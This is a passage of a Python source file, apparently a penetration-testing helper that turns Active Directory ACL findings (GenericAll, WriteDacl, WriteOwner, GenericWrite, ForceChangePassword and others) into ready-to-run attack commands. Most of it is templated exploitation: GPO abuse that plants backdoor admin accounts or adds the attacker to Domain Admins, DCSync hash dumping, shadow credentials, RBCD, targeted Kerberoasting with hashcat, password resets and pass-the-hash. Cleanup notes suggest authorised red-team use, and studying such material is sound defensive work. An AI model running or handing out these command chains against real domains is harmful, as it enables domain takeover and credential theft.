                          'NOT the DN, NOT the FQDN.')
DOMAIN_TARGET_FORMAT = ('DN format (e.g. DC=SUB,DC=POSEIDON,DC=YZX). '
                        'NOT the FQDN with dots.')


def gpo_exploit_block(include_gpb_config=False):
    """Shared GPO exploitation steps used by every GPO attack (v4.3.8).
    Shows BOTH methods (local admin + Domain Admin), both dump paths
    (-use-vss for local admin, -just-dc for DA), refresh timing, filter
    targeting, zsh ! escaping, tool install links, and --cleanup."""
    if include_gpb_config:
        gpb = ('GroupPolicyBackdoor', 'ALT: GroupPolicyBackdoor.py (Synacktiv) - module-based .ini injection',
               "# 1) Module config (Scheduled_task_add.ini):\n"
               "# [MODULECONFIG]\n"
               "# name = Scheduled Tasks\n"
               "# type = computer\n"
               "# [MODULEOPTIONS]\n"
               "# task_type = immediate\n"
               "# program = cmd.exe\n"
               "# arguments = /c \"net localgroup Administrators tmp_svc /add\"\n"
               "# [MODULEFILTERS]\n"
               "# filters = []\n"
               "# 2) Inject (GUID, not display name):\n"
               "python3 gpb.py gpo inject -d '{domain}' --dc '{dc_ip}' -u '{attacker}' -p '{password}' "
               "-m Scheduled_task_add.ini -n '{gpo_guid}'")
    else:
        gpb = ('GroupPolicyBackdoor', 'ALT: GroupPolicyBackdoor.py (Synacktiv) - module-based .ini injection',
               "# git clone https://github.com/synacktiv/GroupPolicyBackdoor.git ; see GenericWrite GPO for the .ini config\n"
               "python3 gpb.py gpo inject -d '{domain}' --dc '{dc_ip}' -u '{attacker}' -p '{password}' "
               "-m Scheduled_task_add.ini -n '{gpo_guid}'")
    return [
        ('method-a-localadmin',
         'METHOD A - create a LOCAL admin (works even when you are NOT Domain Admin)',
         GPO_GUID_NOTE + "\n"
         "python3 pygpoabuse.py '{domain}/{attacker}:{password}' -gpo-id '{gpo_guid}' -dc-ip {dc_ip} \\\n"
         "    -command 'cmd /c net user tmp_svc Pwned123! /add && net localgroup Administrators tmp_svc /add'\n"
         "# zsh: '!' must be escaped as \\! inside DOUBLE quotes, or use SINGLE quotes (as above).\n"
         "# target one host: -filter-enabled -target-dns-name <host.fqdn>   (NOTE: single dash on -filter-enabled)\n"
         "# force-append if the GPO already has a ScheduledTasks.xml: add -f"),
        ('method-b-domainadmin',
         'METHOD B - add the attacker to Domain Admins (enables remote DCSync)',
         "python3 pygpoabuse.py '{domain}/{attacker}:{password}' -gpo-id '{gpo_guid}' -dc-ip {dc_ip} \\\n"
         "    -command 'cmd /c net group \"Domain Admins\" {attacker} /add /domain'"),
        gpb,
        ('refresh-verify',
         'Wait for GPO refresh, then verify (DCs ~5 min; member hosts 90 min +0-30 random)',
         "# force it on a host you control: gpupdate /force\n"
         "nxc smb {dc_ip} -u tmp_svc -p 'Pwned123!'              # METHOD A -> (Pwn3d!) = local admin\n"
         "nxc smb {dc_ip} -u {attacker} -p '{password}'          # METHOD B -> {attacker} now Domain Admin"),
        ('shell-dump',
         'Shell + dump - pick the path that matches the method you used',
         "evil-winrm -i {dc_ip} -u tmp_svc -p 'Pwned123!'        # METHOD A: shell as local admin\n"
         "# METHOD A is LOCAL admin only: -just-dc DCSync FAILS (ERROR_DS_DRA_BAD_DN). Dump via VSS instead:\n"
         "impacket-secretsdump '{domain}/tmp_svc:Pwned123!'@{dc_ip} -use-vss\n"
         "# METHOD B is now Domain Admin -> remote DCSync works:\n"
         "impacket-secretsdump '{domain}/{attacker}:{password}'@{dc_ip} -just-dc"),
        ('cleanup',
         'CLEANUP: remove the scheduled task, the user, and revert any ACL/owner change',
         "python3 pygpoabuse.py '{domain}/{attacker}:{password}' -gpo-id '{gpo_guid}' -dc-ip {dc_ip} --cleanup\n"
         "# METHOD A: net user tmp_svc /delete                 (run on the host)\n"
         "# METHOD B: net group \"Domain Admins\" {attacker} /del /domain"),
    ]


def gpo_dacledit_grant(action='write'):
    """impacket-dacledit FullControl grant/remove on a GPO via -target-dn (confirmed syntax)."""
    verb = 'grant yourself' if action == 'write' else 'remove your'
    return (f'dacledit-{action}', f'{"Grant" if action == "write" else "CLEANUP: remove"} FullControl on the GPO '
            f'(-target-dn, confirmed working)',
            f"impacket-dacledit -action {action} -rights FullControl -principal '{{attacker}}' \\\n"
            f"    -target-dn 'CN={{{{{{gpo_guid}}}}}},CN=Policies,CN=System,{{t_dn_domain}}' \\\n"
            f"    -dc-ip {{dc_ip}} '{{domain}}/{{attacker}}:{{password}}'")


def gpo_owneredit():
    """impacket-owneredit take-ownership on a GPO via -target-dn (confirmed: -new-owner)."""
    return ('owneredit', 'WriteOwner: take ownership of the GPO (-new-owner + -target-dn, confirmed working)',
            GPO_GUID_NOTE + "\n"
            "impacket-owneredit -action write -new-owner '{attacker}' \\\n"
            "    -target-dn 'CN={{{gpo_guid}}},CN=Policies,CN=System,{t_dn_domain}' \\\n"
            "    -dc-ip {dc_ip} '{domain}/{attacker}:{password}'")


# ======================================================================
#  INSTALL LINKS for non-default-Kali tools (v4.3.9)
#  Inlined as comments in the commands that use each tool so the operator
#  never has to go hunt the repo mid-engagement.
# ======================================================================
INSTALL = {
    'pywhisker'          : '# INSTALL: git clone https://github.com/ShutdownRepo/pywhisker && cd pywhisker && pip install -r requirements.txt',
    'targetedKerberoast' : '# INSTALL: git clone https://github.com/ShutdownRepo/targetedKerberoast && cd targetedKerberoast && pip install -r requirements.txt',
    'BadSuccessor'       : '# INSTALL: git clone https://github.com/R8Sec/BadSuccessor && cd BadSuccessor && pip install -r requirements.txt',
    'Coercer'            : '# INSTALL: pipx install coercer',
    'PetitPotam'         : '# INSTALL: git clone https://github.com/topotam/PetitPotam',
    'DFSCoerce'          : '# INSTALL: git clone https://github.com/Wh04m1001/DFSCoerce',
    'printerbug'         : '# INSTALL: git clone https://github.com/dirkjanm/krbrelayx   (printerbug.py ships here)',
    'noPac'              : '# INSTALL: git clone https://github.com/Ridter/noPac && cd noPac && pip install -r requirements.txt',
    'gMSADumper'         : '# INSTALL: git clone https://github.com/micahvandeusen/gMSADumper',
    'krbrelayx'          : '# INSTALL: git clone https://github.com/dirkjanm/krbrelayx   (dnstool.py + krbrelayx.py)',
    'PKINITtools'        : '# INSTALL: git clone https://github.com/dirkjanm/PKINITtools   (gettgtpkinit.py + getnthash.py)',
    'pyGPOAbuse'         : '# INSTALL: git clone https://github.com/Hackndo/pyGPOAbuse.git && cd pyGPOAbuse && pip install -r requirements.txt',
    'GroupPolicyBackdoor': '# INSTALL: git clone https://github.com/synacktiv/GroupPolicyBackdoor.git',
    'timeroast'          : '# INSTALL: git clone https://github.com/SecuraBV/Timeroast   (timeroast.py)',
    # Windows-only tools — need a Windows foothold to run:
    'Rubeus'             : '# WINDOWS TOOL (foothold required): https://github.com/GhostPack/Rubeus (compile) or grab a release build',
    'SharpGPOAbuse'      : '# WINDOWS TOOL (foothold required): https://github.com/FSecureLABS/SharpGPOAbuse (compile)',
    'mimikatz'           : '# WINDOWS TOOL (foothold required): https://github.com/gentilkiwi/mimikatz',
    'SpoolSample'        : '# WINDOWS TOOL (foothold required): https://github.com/leechristensen/SpoolSample',
    'PowerView'          : '# WINDOWS TOOL (foothold required): PowerSploit/PowerView.ps1 (import-module first)',
    # v4.4.0 — most-used tools that ship on recent Kali but not on bare installs
    'certipy-ad'         : '# INSTALL: pipx install certipy-ad   (v5+ needed for -application-policies ESC15/16, -save-configuration ESC4; binary renamed certipy -> certipy-ad)',
    'bloodyAD'           : '# INSTALL: pipx install bloodyAD     (default Kali 2024+; v2 on pip, latest from git: pipx install git+https://github.com/CravateRouge/bloodyAD)',
    'nxc'                : '# INSTALL: pipx install git+https://github.com/Pennyw0rth/NetExec   (NetExec; binary = nxc)',
}

# ======================================================================
#  ATTACKS DATABASE
# ======================================================================

ATTACKS = {}

def A(name, **kw):
    ATTACKS[name] = kw


# -------------------- CATEGORY 1: ACL ABUSE ---------------------------

A('GenericAll',
    severity='CRITICAL', category='ACL abuse',
    description='Full control over target object. Enables EVERY abuse below based on target type.',
    where_to_find=[
        'BloodHound: red "GenericAll" edge from your Owned user to target.',
        'LDAP: nTSecurityDescriptor has an ACE with your SID + access mask 0xF01FF.',
        'Enum command: `bloodyAD -u <you> -p <pass> --host <dc> get writable`',
    ],
    inputs_needed={
        '-s <attacker>' : 'sAMAccountName you control. BloodHound: Owned node -> Properties -> samaccountname.',
        '-t <target>'   : 'See TARGET FORMAT below (format differs per target type).',
        '--target-type' : 'User | Computer | Group | Domain | OU | GPO (BloodHound node icon).',
        '-d <domain>'   : 'FQDN (sern.local), same letters as DC= in DN but dots instead of ,DC=',
        '--dc-ip'       : 'DC IP. Enum: `nxc smb <subnet>/24` or BloodHound Domain node.',
        '-p / -H'       : 'Attacker password OR NT hash.',
    },
    target_format={
        'User'     : 'sAMAccountName (e.g. braun)',
        'Computer' : COMPUTER_TARGET_FORMAT,
        'Group'    : 'cn (e.g. "File Management" -- quote if spaces)',
        'Domain'   : DOMAIN_TARGET_FORMAT,
        'OU'       : 'DN (e.g. OU=Admins,DC=sern,DC=local)',
        'GPO'      : GPO_TARGET_FORMAT,
    },
    examples=[
        "python3 adchain.py lookup GenericAll -s jackie -t DC02 --target-type Computer -d SUB.POSEIDON.YZX --dc-ip 192.168.112.162 -p 'Pwned123!'",
        "python3 adchain.py lookup GenericAll -s braun -t 'DC=SUB,DC=POSEIDON,DC=YZX' --target-type Domain -d SUB.POSEIDON.YZX --dc-ip 192.168.112.162 -p 'Pwned123!'",
    ],
    commands={
        'User': [
            ('bloodyAD', 'Reset target user password (ForceChangePassword path)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set password {t_sam} 'Pwned123!'"),
            ('shadow-cred', 'Shadow Credentials (if WHfB/PKINIT enabled)',
             "certipy-ad shadow auto -u {attacker}@{domain} -p '{password}' -account {t_sam} -dc-ip {dc_ip} -ns {dc_ip}\n# ALTERNATIVE (manual cleanup): pywhisker -d {domain} -u {attacker} -p '{password}' --dc-ip {dc_ip} --target {t_sam} --action add"),
            ('targeted-kerberoast', 'Targeted Kerberoast via SPN write',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set object {t_sam} servicePrincipalName -v 'cifs/pwn'\n"
             "impacket-GetUserSPNs '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -request-user {t_sam} -outputfile /tmp/kerb.txt\n"
             "hashcat -m 13100 /tmp/kerb.txt /usr/share/wordlists/rockyou.txt --force\n"
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove object {t_sam} servicePrincipalName -v 'cifs/pwn'"),
        ],
        'Computer': [
            ('shadow-cred', 'Shadow Credentials - PKINIT auth as computer',
             "certipy-ad shadow auto -u {attacker}@{domain} -p '{password}' -account {t_sam} -dc-ip {dc_ip} -ns {dc_ip}\n# ALTERNATIVE (manual cleanup): pywhisker -d {domain} -u {attacker} -p '{password}' --dc-ip {dc_ip} --target '{t_sam}' --action add"),
            ('rbcd', 'RBCD (write msDS-AllowedToActOnBehalfOfOtherIdentity)',
             "impacket-rbcd '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -action write -delegate-to '{t_sam}' -delegate-from '{attacker}$'"),
            ('reset-pw', 'Reset computer password (LAST RESORT - breaks the computer)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set password {t_sam} 'ChangeMe123!'"),
            ('dc-note', 'If the target IS a Domain Controller: its machine account has DCSync rights by default',
             "# DC machine accounts (DC01$, DC02$) are members of the Domain Controllers group\n"
             "# -> they hold GetChanges + GetChangesAll by default -> they can DCSync.\n"
             "# So on a DC you do NOT need to abuse JACKIE further: pivot through DC02$ itself.\n"
             "# 1) Shadow Creds above gave you DC02$'s NT hash. DCSync AS DC02$ (the machine, NOT JACKIE):\n"
             "impacket-secretsdump '{domain}/{t_sam}@{dc_ip}' -hashes ':<DC_MACHINE_HASH>' -just-dc -dc-ip {dc_ip}\n"
             "#    (-just-dc-user {domain}/krbtgt   to grab only krbtgt for a Golden Ticket)\n"
             "# 2) This dumps ALL domain hashes. PtH as Administrator:\n"
             "impacket-wmiexec -hashes ':<ADMIN_NT>' '{domain}/Administrator@{dc_ip}'"),
            ('auth-trouble', 'invalidCredentials / NoResultError troubleshooting (special chars, FQDN, LDAPS)',
             "# invalidCredentials from pywhisker / impacket-rbcd / certipy usually means ONE of:\n"
             "#  - password has shell-eaten specials (!, $, `, \") -> wrap in SINGLE quotes, or escape: \\!  \\$\n"
             "#  - wrong identity format -> use '{domain}/{attacker}' (DOMAIN\\user or user@domain), not bare user\n"
             "#  - clock skew > 5 min for Kerberos -> sudo ntpdate {dc_ip} (or faketime)\n"
             "# NoResultError '(sAMAccountName=...)' => you passed a DN/FQDN as the target.\n"
             "#  The computer sAMAccountName is the SHORT name + '$' (DC02$), never the DN or FQDN.\n"
             "# LDAPS cert verification fails -> add  -no-validation  (certipy) / use -k with a TGT, or force LDAP."),
        ],
        'Group': [
            ('add-member', 'Add yourself to the group',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add groupMember {t_sam} {attacker}"),
            ('cleanup', 'Remove yourself after exploitation',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove groupMember {t_sam} {attacker}"),
        ],
        'Domain': [
            ('dcsync-shortcut', 'EASIEST: bloodyAD "add dcsync" writes the right ACEs on domain root',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add dcsync {attacker}"),
            ('dacledit-dn', 'ALT: impacket-dacledit with -target-dn (DN, NOT "domain$")',
             "impacket-dacledit -action write -rights DCSync -principal {attacker} -target-dn '{t_dn}' '{domain}/{attacker}:{password}' -dc-ip {dc_ip}"),
            ('powerview', 'ALT: PowerView (Windows foothold)',
             INSTALL['PowerView'] + "\n"
             "Add-DomainObjectAcl -TargetIdentity '{t_dn}' -PrincipalIdentity {attacker} -Rights DCSync"),
            ('dump-ntds', 'FOLLOW-UP: dump NTDS (krbtgt + Administrator hashes)',
             "impacket-secretsdump '{domain}/{attacker}:{password}@{dc_ip}' -just-dc -outputfile /tmp/ntds"),
            ('pth-admin', 'FOLLOW-UP: PtH as Administrator',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'"),
            ('cleanup', 'CLEANUP: remove the DCSync ACEs you wrote on the domain root',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove dcsync {attacker}\n"
             "# if you used dacledit instead: impacket-dacledit -action remove -rights DCSync -principal {attacker} -target-dn '{t_dn}' '{domain}/{attacker}:{password}' -dc-ip {dc_ip}"),
        ],
        'OU': [
            ('note', 'OU GenericAll rare. Normal path: link malicious GPO (see WriteGPLink).',
             "# See WriteGPLink attack"),
            ('bloodyAD', 'Grant yourself permissions on OU children',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add genericAll '{t_dn}' {attacker}"),
        ],
        'GPO': gpo_exploit_block(include_gpb_config=False),
    },
    followup=[
        '1. GenericAll already gives full control of the GPO - go straight to METHOD A/B above.',
        '2. METHOD A yields LOCAL admin -> dump with -use-vss (NOT -just-dc, which needs DA).',
        '3. METHOD B makes you Domain Admin -> remote DCSync with -just-dc works.',
        '4. CLEANUP: --cleanup the task, delete tmp_svc / remove from Domain Admins.',
        '5. Document every GPO/ACL change made + revert it afterwards.',
    ],
    notes=[
        'Passwords with "!" in zsh: wrap in SINGLE quotes OR escape with backslash (\\!). zsh history expansion catches "!".',
        'For Domain: NEVER type "sern.local$" - that is a computer-name shape. Use DN: DC=sern,DC=local.',
        '"bloodyAD add dcsync" is cleaner than dacledit (writes only the 2 needed ACEs, not GenericAll).',
    ],
)

A('WriteDacl',
    severity='CRITICAL', category='ACL abuse',
    description='Can modify target DACL. Grant yourself GenericAll, then follow GenericAll playbook.',
    where_to_find=[
        'BloodHound: red "WriteDacl" edge.',
        'LDAP: attacker SID in target ACL with WRITE_DAC right.',
    ],
    inputs_needed={
        '-s <attacker>' : 'Your sAMAccountName.',
        '-t <target>'   : 'See TARGET FORMAT.',
        '--target-type' : 'User | Computer | Group | Domain | OU | GPO.',
        '-d <domain>'   : 'FQDN.',
        '--dc-ip'       : 'DC IP.',
        '-p / -H'       : 'Password or hash.',
    },
    target_format={
        'User'     : 'sAMAccountName',
        'Computer' : COMPUTER_TARGET_FORMAT,
        'Group'    : 'cn',
        'Domain'   : DOMAIN_TARGET_FORMAT + ' SHORTCUT: `add dcsync` writes directly.',
        'OU'       : 'DN',
        'GPO'      : GPO_TARGET_FORMAT,
    },
    commands={
        'any': [
            ('grant-genericall', 'Step 1: Grant yourself GenericAll on target',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add genericAll {t_id} {attacker}"),
            ('then-exploit', 'Step 2: Now you have GenericAll - follow that playbook',
             "python3 adchain.py lookup GenericAll -s {attacker} -t {target} --target-type {target_type} -d {domain} --dc-ip {dc_ip} -p '{password}'"),
            ('cleanup', 'CLEANUP: remove the GenericAll ACE you granted yourself',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove genericAll {t_id} {attacker}"),
        ],
        'Domain': [
            ('dcsync-direct', 'FASTEST: Write DCSync ACE directly (skip GenericAll)',
             "impacket-dacledit -action write -rights DCSync -principal {attacker} -target-dn '{t_dn}' '{domain}/{attacker}:{password}' -dc-ip {dc_ip}"),
            ('bloodyAD-dcsync', 'ALT: bloodyAD shortcut',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add dcsync {attacker}"),
            ('dump-ntds', 'FOLLOW-UP: dump NTDS',
             "impacket-secretsdump '{domain}/{attacker}:{password}@{dc_ip}' -just-dc -outputfile /tmp/ntds"),
            ('pth', 'FOLLOW-UP: PtH as Administrator',
             "impacket-wmiexec -hashes ':<ADMIN_NT_HASH>' '{domain}/Administrator@{dc_ip}'"),
            ('cleanup', 'CLEANUP: remove the DCSync ACEs you wrote on the domain root',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove dcsync {attacker}\n"
             "# if you used dacledit: impacket-dacledit -action remove -rights DCSync -principal {attacker} -target-dn '{t_dn}' '{domain}/{attacker}:{password}' -dc-ip {dc_ip}"),
        ],
        'GPO': [gpo_dacledit_grant('write')] + gpo_exploit_block(include_gpb_config=False)
               + [gpo_dacledit_grant('remove')],
    },
    followup=['Follow GenericAll follow-up for your target type.',
              'GPO: WriteDacl -> grant FullControl (dacledit -target-dn) -> METHOD A/B above.'],
    notes=[
        'For Domain: adchain v2 BUG was suggesting "sern.local$" - WRONG. Fixed in v4.',
        'LDAPS might be required for RBCD writes if signing enforced.',
    ],
)

A('WriteOwner',
    severity='HIGH', category='ACL abuse',
    description='Take ownership of target, then as owner grant yourself GenericAll.',
    where_to_find=['BloodHound: "WriteOwner" edge.'],
    inputs_needed={'same_as_WriteDacl': 'Same as WriteDacl.'},
    target_format={
        'any' : 'Same as WriteDacl per target type.',
        'GPO' : GPO_TARGET_FORMAT,
    },
    commands={
        'any': [
            ('step1-own', 'Take ownership (record the ORIGINAL owner first - usually Domain Admins)',
             "# record current owner so you can restore it:\n"
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' -M daclread -o TARGET={t_id} ACTION=read\n"
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set owner {t_id} {attacker}"),
            ('step2-grant', 'As owner, grant GenericAll',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add genericAll {t_id} {attacker}"),
            ('step3-exploit', 'Then follow GenericAll playbook',
             "python3 adchain.py lookup GenericAll -s {attacker} -t {target} --target-type {target_type} ..."),
            ('cleanup', 'CLEANUP: remove the ACE you added, then restore the original owner',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove genericAll {t_id} {attacker}\n"
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set owner {t_id} 'Domain Admins'\n"
             "# (use the ORIGINAL owner you recorded in step1 if it was not Domain Admins)"),
        ],
        # Confirmed chain from the Secura.yzx engagement: owneredit -> dacledit -> pyGPOAbuse.
        'GPO': [gpo_owneredit(), gpo_dacledit_grant('write')]
               + gpo_exploit_block(include_gpb_config=False)
               + [gpo_dacledit_grant('remove')],
    },
    followup=['Same as GenericAll.',
              'GPO confirmed chain: owneredit (-new-owner) -> dacledit FullControl -> pyGPOAbuse METHOD A/B.'],
    notes=['WriteOwner is NOT WriteDacl - you first become owner, THEN rewrite DACL.',
           'GPO: both impacket-owneredit and impacket-dacledit need -target-dn (NOT -target). '
           'DN = CN={GUID},CN=Policies,CN=System,DC=<domain-parts>. owneredit uses -new-owner.',
           'Revert owner to Domain Admins afterwards: '
           "impacket-owneredit -action write -new-owner 'Domain Admins' -target-dn '<GPO_DN>' ...",
           "Passwords with '!' in zsh: single-quote them, or escape \\! inside double quotes."],
)

A('Owns',
    severity='HIGH', category='ACL abuse',
    description='You ARE the owner of target. Owners can rewrite DACL.',
    where_to_find=['BloodHound: "Owns" edge (orange).'],
    inputs_needed={'same_as_WriteOwner': 'Same as WriteOwner, skip ownership step.'},
    target_format={
        'any' : 'Same as GenericAll.',
        'GPO' : GPO_TARGET_FORMAT,
    },
    commands={
        'any': [
            ('grant', 'Grant yourself GenericAll (as owner)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add genericAll {t_id} {attacker}"),
            ('exploit', 'Then follow GenericAll',
             "# See GenericAll"),
            ('cleanup', 'CLEANUP: remove the GenericAll ACE you granted yourself',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove genericAll {t_id} {attacker}"),
        ],
        # You are already the owner -> skip owneredit, go straight to dacledit FullControl.
        'GPO': [gpo_dacledit_grant('write')] + gpo_exploit_block(include_gpb_config=False)
               + [gpo_dacledit_grant('remove')],
    },
    followup=['Same as GenericAll.',
              'GPO: you already own it -> dacledit FullControl (-target-dn) -> pyGPOAbuse METHOD A/B.'],
    notes=['GPO: dacledit needs -target-dn (NOT -target). '
           'DN = CN={GUID},CN=Policies,CN=System,DC=<domain-parts>.'],
)

A('GenericWrite',
    severity='HIGH', category='ACL abuse',
    description='Write any attribute (not DACL). Different exploit per target type.',
    where_to_find=['BloodHound: "GenericWrite" edge.'],
    inputs_needed={'standard': 'Same as GenericAll.'},
    target_format={
        'User'     : 'sAMAccountName',
        'Computer' : COMPUTER_TARGET_FORMAT,
        'Group'    : 'cn (= AddMember effectively)',
        'GPO'      : GPO_TARGET_FORMAT,
    },
    commands={
        'User': [
            ('kerberoast-forced', 'Targeted Kerberoast (easiest: dedicated tool)',
             "targetedKerberoast.py -d '{domain}' -u '{attacker}' -p '{password}' --dc-ip {dc_ip}\n"
             "# if it says 'stronger auth required', retry over LDAPS:\n"
             "targetedKerberoast.py -d '{domain}' -u '{attacker}' -p '{password}' --dc-ip {dc_ip} --use-ldaps\n"
             "hashcat -m 13100 output.hash /usr/share/wordlists/rockyou.txt"),
            ('kerberoast-manual', 'Targeted Kerberoast (manual: set SPN then roast)',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set object {t_sam} servicePrincipalName -v 'cifs/pwn'\n"
             "impacket-GetUserSPNs '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -request-user {t_sam} -outputfile /tmp/kerb.txt\n"
             "hashcat -m 13100 /tmp/kerb.txt /usr/share/wordlists/rockyou.txt\n"
             "# CLEANUP: bloodyAD ... remove object {t_sam} servicePrincipalName -v 'cifs/pwn'"),
            ('shadow-cred', 'Shadow Credentials (PREFER THIS if the TGS is AES/etype 18 = uncrackable)',
             "certipy-ad shadow auto -u {attacker}@{domain} -p '{password}' -account {t_sam} -dc-ip {dc_ip} -ns {dc_ip}\n# ALTERNATIVE (manual cleanup): pywhisker -d {domain} -u {attacker} -p '{password}' --dc-ip {dc_ip} --target {t_sam} --action add"),
            ('asreproast-force', 'Force ASREPRoast (set DONT_REQ_PREAUTH) - then REVERT the flag',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add uac {t_sam} -f DONT_REQ_PREAUTH\n"
             "impacket-GetNPUsers '{domain}/' -usersfile <(echo {t_sam}) -no-pass -dc-ip {dc_ip} -format hashcat\n"
             "hashcat -m 18200 asrep.hash /usr/share/wordlists/rockyou.txt\n"
             "# CLEANUP (MUST revert - the account did not have this flag):\n"
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} remove uac {t_sam} -f DONT_REQ_PREAUTH"),
        ],
        'Computer': [
            ('shadow-cred', 'Shadow Credentials (via KeyCredentialLink)',
             "certipy-ad shadow auto -u {attacker}@{domain} -p '{password}' -account {t_sam} -dc-ip {dc_ip} -ns {dc_ip}\n# ALTERNATIVE (manual cleanup): pywhisker -d {domain} -u {attacker} -p '{password}' --dc-ip {dc_ip} --target '{t_sam}' --action add"),
            ('rbcd', 'RBCD attack',
             "impacket-rbcd '{domain}/{attacker}:{password}' -dc-ip {dc_ip} -action write -delegate-to '{t_sam}' -delegate-from '{attacker}$'"),
        ],
        'Group': [
            ('add-self', 'Equivalent to AddMember',
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} add groupMember {t_sam} {attacker}"),
        ],
        # GenericWrite on a GPO = you can already write ScheduledTasks.xml -> abuse directly.
        'GPO': gpo_exploit_block(include_gpb_config=True) + [
            ('SharpGPOAbuse', 'ALT: Windows foothold (takes GPO DISPLAY name, unlike pyGPOAbuse which takes the GUID)',
             INSTALL['SharpGPOAbuse'] + "\n"
             "SharpGPOAbuse.exe --AddComputerTask --TaskName 'Update' --Author 'NT AUTHORITY\\SYSTEM' "
             "--Command 'cmd.exe' --Arguments '/c net user tmp_svc Pwned123! /add && net localgroup Administrators tmp_svc /add' "
             "--GPOName '<GPO_DISPLAY_NAME>'"),
        ],
    },
    followup=['See AddKeyCredentialLink for Shadow Credentials post-exploit; see AllowedToAct for RBCD.',
              'GPO: GenericWrite -> pyGPOAbuse METHOD A (local admin) or METHOD B (Domain Admin) above.'],
    notes=['GPO: pyGPOAbuse.py -gpo-id takes the GUID (from BH distinguishedname CN={GUID}), NOT the display name. '
           'SharpGPOAbuse.exe --GPOName takes the display name instead.',
           'GroupPolicyBackdoor.py (Synacktiv) is the module-based alternative; see the config above.',
           "Passwords with '!' in zsh: single-quote them or escape \\! inside double quotes.",
           'If targeted Kerberoast returns an AES TGS (etype 17/18) you usually cannot crack it -> '
           'switch to Shadow Credentials (certipy-ad shadow auto), which needs no cracking at all.'],
)

A('ForceChangePassword',
    severity='HIGH', category='ACL abuse',
    description='Reset target user password without the old one.',
    where_to_find=[
        'BloodHound: "ForceChangePassword" edge from your Owned user to the target User node.',
        'LDAP: nxc ldap {dc_ip} -u <you> -p <pass> -M daclread -o TARGET=<target> ACTION=read  (look for User-Force-Change-Password ext-right, GUID 00299570-246d-11d0-a768-00aa006e0529).',
        'Target sAMAccountName: BloodHound node -> Properties -> samaccountname.',
    ],
    inputs_needed={
        '-t'  : 'User sAMAccountName. BloodHound: target node -> Properties -> samaccountname.',
        '--target-type': 'User (always).',
    },
    target_format={'User': 'sAMAccountName'},
    commands={
        'User': [
            ('bloodyAD', 'Reset with bloodyAD (default Kali)',
             "# {t_sam} = target sAMAccountName (BH: node -> Properties -> samaccountname)\n"
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set password {t_sam} 'Pwned123!'"),
            ('net-rpc', 'ALT: net rpc (Samba, default Kali)',
             "net rpc password '{t_sam}' 'Pwned123!' -U '{domain}/{attacker}%{password}' -S {dc_ip}"),
            ('rpcclient', 'ALT: rpcclient (default Kali)',
             "rpcclient -U '{domain}/{attacker}%{password}' {dc_ip} -c 'setuserinfo2 {t_sam} 23 Pwned123!'"),
            ('nxc', 'ALT: nxc change-password module (default Kali)',
             "nxc smb {dc_ip} -u {attacker} -p '{password}' -M change-password -o USER={t_sam} NEWPASS='Pwned123!'"),
            ('powerview', 'ALT: PowerView (Windows foothold required)',
             INSTALL['PowerView'] + "\n"
             "Set-DomainUserPassword -Identity {t_sam} -AccountPassword (ConvertTo-SecureString 'Pwned123!' -AsPlainText -Force)"),
            ('cleanup', 'CLEANUP: the old password is UNRECOVERABLE - document it and warn the owner',
             "# There is NO revert: a force-change discards the old hash, so you cannot restore it.\n"
             "# 1) Record in your report: account {t_sam}, old pw lost, new pw set to 'Pwned123!'.\n"
             "# 2) Hand the account back by setting a fresh pw the owner chooses (or ask them to reset):\n"
             "bloodyAD -d {domain} -u {attacker} -p '{password}' --host {dc_ip} set password {t_sam} '<OWNER_CHOSEN_PW>'\n"
             "# 3) If 'pwdLastSet' / must-change-at-logon matters, note it - the owner may need a helpdesk reset."),
        ],
    },
    followup=[
        'Login: evil-winrm -i <host> -u {t_sam} -p "Pwned123!"',
        'TGT: impacket-getTGT "{domain}/{t_sam}:Pwned123!" -dc-ip {dc_ip}',
    ],
    notes=['DESTROYS the old password - there is NO revert. Document it and return the account (see CLEANUP).',
           'Password policy may reject "Pwned123!" (complexity/length/history). If you get '
           'STATUS_PASSWORD_RESTRICTION, pick a longer/complex value.',
           'Account may be in Protected Users or have pwdLastSet locked - a reset can still fail; try a different edge.'],
)

A('AddMember',
    severity='HIGH', category='ACL abuse',
    description='Add arbitrary members to group. Chain into any group-based privilege.',
    where_to_find=[
        'BloodHound: "AddMember" / "AddSelf" / "WriteMember" edge to a Group node.',
        'Target group cn: BloodHound node -> Properties -> name / samaccountname (quote if it contains spaces).',
        'What the group grants: BloodHound -> group node -> "First Degree Group Memberships" / outbound edges.',
    ],
    inputs_needed={
        '-t'  : 'Group cn (quote if spaces). BloodHound: group node -> Properties -> samaccountname.',
        '--target-type': 'Group.',
    },
